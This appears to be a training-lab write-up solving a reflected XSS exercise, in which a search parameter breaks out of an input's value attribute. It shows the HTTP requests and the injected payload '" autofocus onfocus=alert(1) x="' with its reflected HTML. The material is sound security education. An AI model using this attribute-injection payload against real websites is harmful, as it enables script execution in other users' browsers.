

# Lab: Reflected XSS into attribute with angle brackets HTML-encoded

## Lab Description

This lab contains a reflected cross-site scripting vulnerability in the search blog functionality where angle brackets are HTML-encoded.

To solve this lab, perform a cross-site scripting attack that injects an attribute and calls the `alert` function.

## Step 1: Inspecting the Search Functionality

I started by submitting a simple search term (`test123`) to observe how the application handles and reflects user input.

**Request:**
```http
GET /?search=test123 HTTP/2
Host: 0a00006b048e2d6e822ff65000d800c6.web-security-academy.net
```

**Response:**

The search term was reflected in two locations:

```html
<h1>0 search results for 'test123'</h1>
```

```html
<input type=text placeholder='Search the blog...' name=search value="test123">
```

**Observations:**
- The search parameter is reflected in the results heading.
- The same parameter is also reflected inside the input element's `value` attribute.

**Analysis:**

The reflection inside the `value` attribute is particularly interesting because it places user-controlled input within an HTML attribute context.

**Screenshot:**

![Search parameter reflected in the page](images/01_search_reflection.png)

## Step 2: Testing the Attribute Context

To investigate how special characters are handled, I sent a double quote (`"`) as the search parameter using its URL-encoded representation (`%22`).

**Request:**
```http
GET /?search=%22 HTTP/2
Host: 0a00006b048e2d6e822ff65000d800c6.web-security-academy.net
```

**Response:**

The search parameter was reflected in two different locations:

1. Inside the search results heading:
```html
<h1>0 search results for '&quot;'</h1>
```

2. Inside the input element's `value` attribute:
```html
<input type=text placeholder='Search the blog...' name=search value=""">
```

**Observations:**
- In the heading, the double quote was HTML-encoded as `&quot;`.
- In the input element, the double quote was reflected without encoding.
- The unencoded double quote can terminate the existing `value` attribute.

**Analysis:**

This behavior indicates that the search functionality handles the same input differently depending on its HTML context. Although the character is encoded in the heading, it remains unescaped in the input's double-quoted `value` attribute.

This an opportunity to break out of the existing attribute and inject additional HTML attributes without relying on angle brackets.

**Screenshot:**

![Double quote reflected inside the input value attribute](images/02_attribute_context_test.png)

## Step 3: Injecting Additional HTML Attributes

After confirming that the double quote was reflected without encoding inside the input's `value` attribute, I tested whether additional HTML attributes could be injected.

I submitted the following payload:

```text
%22%20autofocus%20onfocus=alert(1)%20x=%22
```

**Request:**
```http
GET /?search=%22%20autofocus%20onfocus=alert(1)%20x=%22 HTTP/2
Host: 0a00006b048e2d6e822ff65000d800c6.web-security-academy.net
```

**Response:**

The application reflected the payload inside the input element:

```html
<input type=text placeholder='Search the blog...' name=search value="" autofocus onfocus=alert(1) x="">
```

**Observations:**
- The original `value` attribute was successfully terminated.
- The `autofocus` attribute was injected.
- The `onfocus` event handler containing `alert(1)` was successfully inserted.
- The remaining quotation mark was handled using the additional `x` attribute.

**Analysis:**

The response confirms that additional HTML attributes can be injected into the existing input element without using angle brackets.

The `onfocus` event handler is now part of the generated HTML. However, inspecting the response in Burp Repeater does not execute JavaScript, so browser-side execution still needs to be verified.

**Screenshot:**

![Successful injection of autofocus and onfocus attributes](images/03_attribute_injection.png)

